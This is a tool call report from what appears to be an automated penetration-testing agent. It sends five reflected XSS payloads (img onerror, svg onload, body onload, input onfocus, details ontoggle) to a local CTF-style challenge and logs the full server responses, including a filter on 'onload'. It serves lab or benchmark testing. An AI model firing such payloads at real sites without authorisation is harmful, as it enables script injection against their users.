# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-4
- **Identifier**: xss_encoded_space_no_slash_byp
- **Call ID**: 3EOV8Ed2Qb8YOBdsndfPdxS2bR1

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32811
concurrent: 5
delay-seconds: 0
https: auto
keyword: flag
max-body-size: 4096
method: GET
paths: |-
    /page?name=<img%20src=x%20onerror=alert(XSS)>
    /page?name=<svg%20onload=alert(XSS)>
    /page?name=<body%20onload=alert(XSS)>
    /page?name=<input%20onfocus=alert(XSS)%20autofocus>
    /page?name=<details%20open%20ontoggle=alert(XSS)>
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [3/5] /page?name=<body%20onload=alert(XSS)> -> Status: 200, Size: 815 bytes
[info] [2/5] /page?name=<svg%20onload=alert(XSS)> -> Status: 200, Size: 815 bytes
[info] [1/5] /page?name=<img%20src=x%20onerror=alert(XSS)> -> Status: 200, Size: 924 bytes
[info] [5/5] /page?name=<details%20open%20ontoggle=alert(XSS)> -> Status: 200, Size: 928 bytes
[info] [4/5] /page?name=<input%20onfocus=alert(XSS)%20autofocus> -> Status: 500, Size: 290 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2482116733.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #3 ---
Path: /page?name=<body%20onload=alert(XSS)>
Status: 200
Size: 815 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 10:10:41 GMT
Content-Length: 815


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss12.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'onload'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
Path: /page?name=<svg%20onload=alert(XSS)>
Status: 200
Size: 815 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 10:10:41 GMT
Content-Length: 815


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss12.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'onload'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


--- Request #1 ---
Path: /page?name=<img%20src=x%20onerror=alert(XSS)>
Status: 200
Size: 924 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 10:10:41 GMT
Content-Length: 924


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss12.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." > <img src=x onerror=alert(XSS)>>
                </form>
            </div>
        </div>
    </html>


--- Request #5 ---
Path: /page?name=<details%20open%20ontoggle=alert(XSS)>
Status: 200
Size: 928 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 10:10:41 GMT
Content-Length: 928


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss12.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." > <details open ontoggle=alert(XSS)>>
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /page?name=<input%20onfocus=alert(XSS)%20autofocus>
Status: 500
Size: 290 bytes
HTTPS: false
Response:
HTTP/1.0 500 INTERNAL SERVER ERROR
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 10:10:41 GMT
Content-Length: 290

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 3      /page?name=<body%20onload=alert(XSS)>              200      815       
[info] 2      /page?name=<svg%20onload=alert(XSS)>               200      815       
[info] 1      /page?name=<img%20src=x%20onerror=alert(XSS)>      200      924       
[info] 5      /page?name=<details%20open%20ontoggle=alert(X...   200      928       
[info] 4      /page?name=<input%20onfocus=alert(XSS)%20auto...   500      290       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
